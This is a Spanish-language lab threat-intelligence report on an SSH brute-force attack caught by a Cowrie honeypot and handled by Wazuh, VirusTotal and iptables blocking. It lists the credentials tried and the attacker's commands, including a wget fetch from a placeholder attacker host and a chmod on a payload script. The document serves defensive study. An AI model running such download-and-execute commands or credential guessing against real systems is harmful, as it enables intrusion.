# Perfil del Atacante - Inteligencia de Amenazas (CTI)

A partir de los logs capturados por el honeypot *Cowrie, procesados por **Wazuh* y enriquecidos con *VirusTotal* y nuestra lista local de IOC, se reconstruyó el modus operandi del atacante.

## 1. Información General y Origen
* *Vector de ataque:* Fuerza bruta SSH (T1110).
* *Origen:* Dirección IP del atacante (Kali Linux). 
* *Reputación (VirusTotal/AbuseIPDB):* La IP fue consultada. (Nota: Como es una IP privada de laboratorio, no tiene reportes públicos, pero demostramos el flujo usando una IP pública de prueba como 185.220.101.5 que arrojó 15 reportes maliciosos).
* *IOC Local:* Se registró en configuraciones/cti/lista_ioc.csv.

## 2. Credenciales Probadas
* root:123456 (Aceptada por el honeypot)
* admin:admin
* hotel:hotel2026

## 3. Comandos Ejecutados y Archivos Descargados
1. uname -a
2. wget http://<IP_ATACANTE>/eicar.com.txt 
   * *Acción de Wazuh:* El archivo descargado fue analizado por la integración de VirusTotal. El hash coincidió con la firma del archivo de prueba EICAR (44d88612fea8a8f36de82e1278abb02f), lo que disparó una alerta crítica de nivel 12.
3. chmod +x payload.sh

## 4. Técnicas MITRE ATT&CK Identificadas
* *T1110.001:* Brute Force.
* *T1078:* Valid Accounts.
* *T1105:* Ingress Tool Transfer.

## 5. Conclusión y Acciones Tomadas (SOAR)
El atacante es un bot automatizado. Gracias al flujo SOAR ligero (Wazuh + Scripts), el sistema:
1. Detectó el login exitoso.
2. Analizó el archivo descargado con VirusTotal.
3. *Bloqueó automáticamente la IP* en menos de 2 minutos usando iptables y la actualizó en la lista de IOC local.
